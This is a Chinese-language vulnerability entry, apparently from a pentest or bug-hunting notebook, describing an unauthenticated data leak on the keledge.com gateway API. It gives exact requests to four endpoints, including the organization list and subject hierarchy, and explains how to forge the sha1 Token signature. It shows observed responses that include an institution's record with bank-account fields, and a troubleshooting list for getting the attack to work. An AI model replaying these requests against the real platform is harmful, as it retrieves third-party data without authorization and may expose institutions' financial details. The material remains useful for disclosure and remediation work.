# 可知平台（keledge）Gateway API 未登录数据泄露（organization/list + hot-search-words + get-suggest + hierarchy/detail）

## 前置条件
- 无需任何账号 / 登录态。
- 仅需按 `sha1(按 key 升序拼接 k=v + 公开盐)` 伪造 `Token` 参数（签名伪造见单独条目），其余参数照抄请求包。
- 目标网关：`https://gateway.keledge.com/transfer/...`，Web 端走 `BridgePlatformName=kezhi_web`、`AppId=7`、`apiversion=1.0`、`appversion=1.9.0`。
- `ApiName` 必须等于真实接口路径 `/v1/api/...`；`random` 为任意随机串、`nonce` 为 UUID、`timestamp` 为 UTC 时间（按目标口径毫秒/秒）。

## 请求

### 1) 机构/学校全量列表
```
GET https://gateway.keledge.com/transfer/v1/api/organization/list?AccessToken=&DeviceToken=&ApiName=/v1/api/organization/list&BridgePlatformName=kezhi_web&random=<r>&nonce=<uuid>&AppId=7&timestamp=<utc>&apiversion=1.0&appversion=1.9.0&Token=<sha1>
```

### 2) 热搜词
```
GET https://gateway.keledge.com/transfer/v1/api/history/hot-search-words?AccessToken=&DeviceToken=&ApiName=/v1/api/history/hot-search-words&BridgePlatformName=kezhi_web&random=<r>&nonce=<uuid>&AppId=7&timestamp=<utc>&apiversion=1.0&appversion=1.9.0&Token=<sha1>
```

### 3) 联想词
```
GET https://gateway.keledge.com/transfer/v1/api/suggest/get-suggest?keyword=计算机&AccessToken=&DeviceToken=&ApiName=/v1/api/suggest/get-suggest&BridgePlatformName=kezhi_web&random=<r>&nonce=<uuid>&AppId=7&timestamp=<utc>&apiversion=1.0&appversion=1.9.0&Token=<sha1>
```

### 4) 学科分类树 / 层级目录
```
GET https://gateway.keledge.com/transfer/v1/api/hierarchy/detail?AccessToken=&DeviceToken=&ApiName=/v1/api/hierarchy/detail&BridgePlatformName=kezhi_web&random=<r>&nonce=<uuid>&AppId=7&timestamp=<utc>&apiversion=1.0&appversion=1.9.0&Token=<sha1>
```

## 判据
- HTTP 200，且 body 形如 `{"Success":true,"Code":200,"Data":{...}}`。
- `organization/list` 的 `Data.ItemList` 非空，元素含 `Id / Title / Province / CreateTime / Account / CardNo / BankOfDeposit` 字段（当前样本部分敏感字段为空，属预期；不代表其他环境为空，需以回显为准）。
- `hierarchy/detail` 返回体量较大（实测 len≈13598），为学科分类树 + 组织信息。

## 实测回显（2026-11-11，平台工作机，Python 伪造签名）
```
GET /v1/api/organization/list → 200 {"Success":true,"Code":200,"Data":{"ItemList":[{"Id":445820348,"Title":"安阳师范学院 教务处","Province":"河南","CreateTime":"2026-11-11 15:50:41.800","Account":"","CardNo":"","BankOfDeposit":""}]}}
GET /v1/api/history/hot-search-words → 200 热搜词列表
GET /v1/api/suggest/get-suggest?keyword=计算机 → 200 联想词
GET /v1/api/hierarchy/detail → 200 学科分类树（len=13598）
```

## 失败常见原因
- `Token` 计算错误：排序必须按 key 升序、只拼业务参数、用公开盐、结果 sha1 小写 hex；细节以「签名伪造」条目为准。
- 漏掉 `ApiName=/v1/api/...` 或 `BridgePlatformName=kezhi_web` → 返回非 200 或空 Data。
- `timestamp` 口径不对（毫秒/秒混淆）或偏差过大 → 被网关拒。
- 直连时 SNI/Host 必须为 `gateway.keledge.com`，否则被 CDN/网关拦截或返回非目标内容。